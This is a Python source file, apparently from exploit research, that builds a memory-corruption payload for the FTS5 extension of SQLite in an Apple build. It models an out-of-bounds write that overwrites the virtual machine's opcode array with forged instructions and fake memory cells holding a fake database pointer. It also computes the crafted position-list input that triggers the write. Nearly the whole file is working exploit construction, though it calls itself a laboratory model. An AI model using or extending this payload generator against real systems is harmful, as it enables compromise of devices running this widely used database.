#!/usr/bin/env python3
"""apple_model.py - Issue 4 generalized output stream S (2048 bytes) for the
Apple 27.3 Vdbe geometry (laboratory model, no iPhone).

Differences from agents/issue4-gen/tools/model.py (vanilla 3.54.0, S=2024):
  - VdbeOp 40 bytes, Apple 27.3 opcode numbers: Integer 73, ResultRow 86,
    Halt 72 (same numbers as SQLite 3.53.0; Apple 27.3 dylib is dated
    2026-04-09 and uses the pre-3.54 numbering, see RAPPORT.md).
  - Mem = 64 bytes (Apple queue +0x38): u.i 0, z 8, n 16, flags 20,
    enc 22, eSubtype 23, db 24, szMalloc 32, uTemp 36, zMalloc 40,
    xDel 48, queue 56..63.
  - pIdxSelect: nOp=18, nOpAlloc=25, nMem=7, nVar=2, nCursor=3;
    aOp allocation req=1000 -> XZone block 1024; MakeReady (Apple uses
    the real block size: nFree = 1024 - 720 = 304):
      slots 0..17   : 0..719      (18 opcodes of the clean program)
      free tail     : 720..871    (152 bytes: forged slots 18..21 live here)
      apCsr[0..2]   : 872..895    (24 bytes)
      aVar[0]       : 896..959    (Mem 64)
      aVar[1]       : 960..1023   (Mem 64)
    Slot 22 starts at 880 and overlaps apCsr[1]/aVar[0]: never use slots
    >= 22.  Usable forged slots: 0..21 (slot 21's nCycle = apCsr[0] = 0).
  - The overflow writes S[1024..2048) over the whole 1024-byte block:
      T[0..119]     A : 3 forged VdbeOp slots (Integer, ResultRow, Halt)
      T[120..871]   B : 752 bytes: steer, 10-byte cycles [05 ff*9], pads,
                        jump varint to v0 (v0 > 127: 2-byte varint)
      T[872..1023]  C : apCsr 24 + aVar[0] 64 + aVar[1] 64 (fixed bytes)
  - The fixed bytes of C change the varint walk by -103 (min -129), so the
    entry value v0 into C must be >= 129; nCol is therefore 160 (>100).
- The varint machinery (S -> input poslist, exact callback simulation) is
  the same as model.py: walk w_k = w_{k-1} + d_k - 2, w_k in colset C,
  1 not in C, nCol > max(C), input <= 1016 bytes (nSpace stays 1024).
"""
import struct

HOME_HI = 0x05
DROP = bytes([0xFF] * 9)
CYCLE = bytes([HOME_HI]) + DROP      # 10 bytes: w -> w+3 -> w
PAD = 0x02                            # delta 2: w -> w

OP_INTEGER = 73     # Apple 27.3 / SQLite 3.53.0 numbering
OP_RESULTROW = 86
OP_HALT = 72

MEM_SIZE = 64
MEM_INT = 0x0004
FAKE_DB = 0x600000000000

NCOL = 160          # max(C) <= 138 ; > 100 (dynamic colset path)


def putvarint_signed(v):
    """sqlite3Fts5PutVarint(p, (u64)(i64)v)"""
    u = v & 0xFFFFFFFFFFFFFFFF
    if u <= 0x7F:
        return bytes([u])
    if u <= 0x3FFF:
        return bytes([((u >> 7) & 0x7F) | 0x80, u & 0x7F])
    if u & 0xFF00000000000000:
        out = bytearray(9)
        out[8] = u & 0xFF
        u >>= 8
        for i in range(7, -1, -1):
            out[i] = (u & 0x7F) | 0x80
            u >>= 7
        return bytes(out)
    groups = []
    while u:
        groups.append(u & 0x7F)
        u >>= 7
    groups.reverse()
    return bytes([(g | 0x80) for g in groups[:-1]] + [groups[-1]])


def slot_bytes(op, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0, nexec=0, ncycle=0):
    """Apple 27.3 VdbeOp: 40 bytes, fields identical to vanilla."""
    b = bytearray(40)
    b[0] = op & 0xFF
    b[1] = p4type & 0xFF
    struct.pack_into("<H", b, 2, p5 & 0xFFFF)
    struct.pack_into("<i", b, 4, p1)
    struct.pack_into("<i", b, 8, p2)
    struct.pack_into("<i", b, 12, p3)
    struct.pack_into("<Q", b, 16, p4 & 0xFFFFFFFFFFFFFFFF)
    struct.pack_into("<Q", b, 24, nexec & 0xFFFFFFFFFFFFFFFF)
    struct.pack_into("<Q", b, 32, ncycle & 0xFFFFFFFFFFFFFFFF)
    return bytes(b)


def mem_bytes(fake_db=FAKE_DB, segid=1, naive=False):
    """Mem 64 bytes (Apple 27.3).  aVar[0] = {u.i=segid, flags=MEM_Int,
    db=fake_db, szMalloc=0, zMalloc=0, xDel=0, queue=0}; aVar[1] the same
    without the value/flags.  Every byte of db is < 0x80 so it travels as
    one-byte varints in the single-byte stream."""
    ptr = fake_db.to_bytes(8, "little")
    assert all(b < 0x80 for b in ptr), "pointer bytes must be < 0x80"
    b = bytearray(MEM_SIZE)
    if not naive and segid:
        struct.pack_into("<q", b, 0, segid)
        struct.pack_into("<H", b, 20, MEM_INT)
    b[24:32] = ptr
    return bytes(b)


def tail_bytes(fake_db=FAKE_DB, segid=1, naive=False):
    """C region: apCsr[0..2] = 0 (24) + aVar[0] (64) + aVar[1] (64) = 152."""
    return bytes(24) + mem_bytes(fake_db, segid, naive) + mem_bytes(fake_db, 0, False)


def program_slots(p1_val=2, rr_p1=1, rr_p2=1, halt_p1=0, mode="int"):
    """A region (120 bytes): 3 slots.
    mode=int : Integer(p1=P1,p2=1) ; ResultRow(p1=1,p2=1) ; Halt(p1=0)
    mode=halt: Halt(p1=0) ; 80 pad bytes (0x02) in filler slots 1..2
    (filler bytes 0x02 => p4type byte +1 = 2 > P4_FREE_IF_LE(-7))."""
    if mode == "halt":
        return slot_bytes(OP_HALT, p1=halt_p1, p2=0) + bytes([PAD]) * 80
    return (slot_bytes(OP_INTEGER, p1=p1_val, p2=1)
            + slot_bytes(OP_RESULTROW, p1=rr_p1, p2=rr_p2)
            + slot_bytes(OP_HALT, p1=halt_p1, p2=0))


def parse_out(S):
    """Decode S as SQLite/FTS5 varints; signed i64 value for each."""
    out = []
    i = 0
    n = len(S)
    while i < n:
        v = S[i]
        if v < 0x80:
            out.append((v, 1))
            i += 1
            continue
        j = i + 1
        val = v & 0x7F
        k = 1
        while j < n and k < 8:
            b = S[j]
            val = (val << 7) | (b & 0x7F)
            j += 1
            k += 1
            if not (b & 0x80):
                break
        else:
            if j < n:
                val = (val << 8) | S[j]
                j += 1
                k = 9
        if k == 9 or val >= (1 << 63):
            val = val - (1 << 64)
        out.append((val, j - i))
        i = j
    return out


def walk(S):
    """Emitted walk w_k = w_{k-1} + d_k - 2 starting from w_{-1}=0."""
    w = 0
    ws = []
    ds = []
    for d, ln in parse_out(S):
        w = w + d - 2
        ws.append(w)
        ds.append((d, ln))
    return w, ws, ds


def build_input(S, C):
    """Build the input poslist whose fts5PoslistOffsetsCallback output is S
    for colset C.  Same algorithm as issue4-gen model.py."""
    Cset = set(C)
    w = 0
    cur = 0
    inp = bytearray()
    ws = []
    for d, ln in parse_out(S):
        w_new = w + d - 2
        if w_new not in Cset:
            raise ValueError("w_new=%d (d=%d) not in colset" % (w_new, d))
        if d >= 0:
            assert cur == w, (cur, w)
            inp += putvarint_signed(d)
            cur = w_new
        else:
            x = cur
            steps = []
            ok = False
            while x >= w_new - 125:
                if x <= w_new + 2 and x not in Cset:
                    v = w_new + 2 - x
                    if 0 <= v <= 127:
                        steps.append(v)
                        ok = True
                        break
                if x - 2 in Cset and x - 1 in Cset:
                    break
                if x - 2 >= w_new - 125 and x - 2 not in Cset:
                    steps.append(0)
                    x -= 2
                elif x - 1 >= w_new - 125 and x - 1 not in Cset:
                    steps.append(1)
                    x -= 1
                else:
                    break
            if not ok:
                raise ValueError("no descent path from %d to %d" % (cur, w_new))
            for v in steps:
                inp.append(v)
            cur = w_new
        w = w_new
        ws.append(w)
    return bytes(inp), ws


def simulate(poslist, C):
    """Exact Python copy of fts5PoslistOffsetsCallback (3.53.0 = Apple 27.3
    source generation): iRead += v - 2 ; if iRead in C emit varint(iRead+2-iWrite)."""
    Cset = set(C)
    i = 0
    iRead = 0
    iWrite = 0
    out = bytearray()
    n = len(poslist)
    while i < n:
        a = poslist[i]
        if not (a & 0x80):
            v = a
            i += 1
        else:
            b = poslist[i + 1]
            if not (b & 0x80):
                v = ((a & 0x7F) << 7) | b
                i += 2
            else:
                c = poslist[i + 2]
                if not (c & 0x80):
                    v = ((a & 0x7F) << 14) | ((b & 0x7F) << 7) | c
                    i += 3
                else:
                    j = i + 1
                    val = a & 0x7F
                    k = 1
                    while j < n and k < 8:
                        bb = poslist[j]
                        val = (val << 7) | (bb & 0x7F)
                        j += 1
                        k += 1
                        if not (bb & 0x80):
                            break
                    else:
                        if j < n:
                            val = (val << 8) | poslist[j]
                            j += 1
                            k = 9
                    v = (val & 0xFFFFFFFF) & 0x7FFFFFFF
                    i = j
        iVal = v + iRead - 2
        iRead = iVal
        if iVal in Cset:
            out += putvarint_signed(iVal + 2 - iWrite)
            iWrite = iVal
    return bytes(out), iRead, iWrite


def _walk_fixed(bs, w):
    for b in bs:
        if b >= 0x80:
            raise ValueError("multi-byte varint in fixed region")
        w = w + b - 2
    return w


def _try_design(a, v0, A, naive, fake_db, ncol):
    """Try one (a, v0) parameter pair; raise ValueError if infeasible."""
    T_region = tail_bytes(fake_db, 1, naive)
    # P (1024): cycles [05 ff*9] from w=0, pads, 1-byte jump to a
    jump_p = a + 2
    assert 0 <= jump_p <= 127
    rest = 1024 - 1
    cycles_p = rest // 10
    pad_p = rest - cycles_p * 10
    P = CYCLE * cycles_p + bytes([PAD]) * pad_p + bytes([jump_p])
    assert len(P) == 1024
    # A (120 bytes): walk from a
    a_end = _walk_fixed(A, a)
    # steer from a_end down to 0 avoiding value 1 (1 not in C)
    st = bytearray()
    x = a_end
    while x > 0:
        if x - 2 >= 0 and x - 2 != 1:
            st.append(0x00)
            x -= 2
        elif x - 1 >= 0 and x - 1 != 1:
            st.append(0x01)
            x -= 1
        else:
            raise ValueError("steer stuck at %d" % x)
    assert x == 0
    jv = putvarint_signed(v0 + 2)       # from w=0 -> w_new = v0
    rest_b = 752 - len(st) - len(jv)
    if rest_b < 0:
        raise ValueError("B too short")
    B = bytes(st) + CYCLE * (rest_b // 10) + bytes([PAD]) * (rest_b % 10) + jv
    assert len(B) == 752
    assert len(T_region) == 152
    T = A + B + T_region
    assert len(T) == 1024
    S = P + T
    assert len(S) == 2048
    w_end, ws, ds = walk(S)
    C = sorted(set(ws))
    if 1 in C or min(ws) < 0 or max(ws) >= ncol:
        raise ValueError("walk out of bounds (min=%d max=%d 1inC=%s)"
                         % (min(ws), max(ws), 1 in C))
    inp, _ = build_input(S, C)
    out, _, _ = simulate(inp, set(C))
    if out != S:
        raise ValueError("simulate != S")
    n9 = sum(1 for _d, ln in ds if ln == 9)
    return {"S": S, "P": P, "A": A, "B": B, "T": T, "Cb": T_region,
            "C": C, "input": inp, "a": a, "v0": v0, "a_end": a_end,
            "steer": bytes(st), "jump": jv, "w_end": w_end, "ws": ws,
            "ds": ds, "n9": n9, "ncol": ncol, "naive": naive,
            "mode": "halt" if A[0] == OP_HALT and len(A) == 120 and A[1] == PAD else "int",
            "fake_db": fake_db}


def design(fake_db=FAKE_DB, p1_val=2, rr_p1=1, rr_p2=1, halt_p1=0,
           mode="int", naive=False, ncol=NCOL, search=True):
    """Build the Apple frame S=2048.  Raises on inconsistency.
    Fixed parameters found by search (ncol=160): int2 (a=4,v0=133),
    int4 (2,133), halt (8,133), naive (4,138).  search=False reuses these
    fixed values."""
    if mode == "halt":
        A = program_slots(halt_p1=halt_p1, mode="halt")
    else:
        A = program_slots(p1_val, rr_p1, rr_p2, halt_p1, mode="int")
    fixed = {("int", False): (4, 133), ("int", True): (4, 138),
             ("halt", False): (8, 133), ("halt", True): (4, 138)}
    if not search:
        a, v0 = fixed[(mode, naive)]
        d = _try_design(a, v0, A, naive, fake_db, ncol)
        d["mode"] = mode
        return d
    last = None
    for a in range(0, 100):
        for v0 in range(125, ncol):
            try:
                d = _try_design(a, v0, A, naive, fake_db, ncol)
            except (ValueError, AssertionError, IndexError) as e:
                last = e
                continue
            d["mode"] = mode
            return d
    raise ValueError("no feasible Apple frame: %r" % (last,))


def report(d, verbose=True):
    S = d["S"]
    w_end, ws, ds = walk(S)
    C = sorted(set(ws))
    n9 = sum(1 for _x, ln in ds if ln == 9)
    if verbose:
        print("S len=%d varints=%d (9-byte=%d) walk min=%d max=%d end=%d"
              % (len(S), len(ds), n9, min(ws), max(ws), w_end))
        print("C size=%d max=%d 1 in C=%s nCol=%d" % (len(C), max(C), 1 in C, d["ncol"]))
        print("a=%d v0=%d a_end=%d steer=%s jump=%s"
              % (d["a"], d["v0"], d["a_end"], d["steer"].hex(), d["jump"].hex()))
        print("input len=%d simulate==S: %s" % (len(d["input"]), True))
    return {"C": C, "input": d["input"], "ok": True}


if __name__ == "__main__":
    for tag, kw in (("int2", {}), ("int4", dict(p1_val=4)),
                    ("halt", dict(mode="halt")), ("naive", dict(naive=True))):
        d = design(**kw)
        print("==", tag)
        report(d)
        T = d["T"]
        print("  slots: 0x%02x 0x%02x 0x%02x  | T[872:896]=%s | mem0.db=%#x mem0.flags=%#x"
              % (T[0], T[40], T[80], T[872:896].hex()[:16] + "..",
                 int.from_bytes(T[896 + 24:896 + 32], "little"),
                 int.from_bytes(T[896 + 20:896 + 22], "little")))
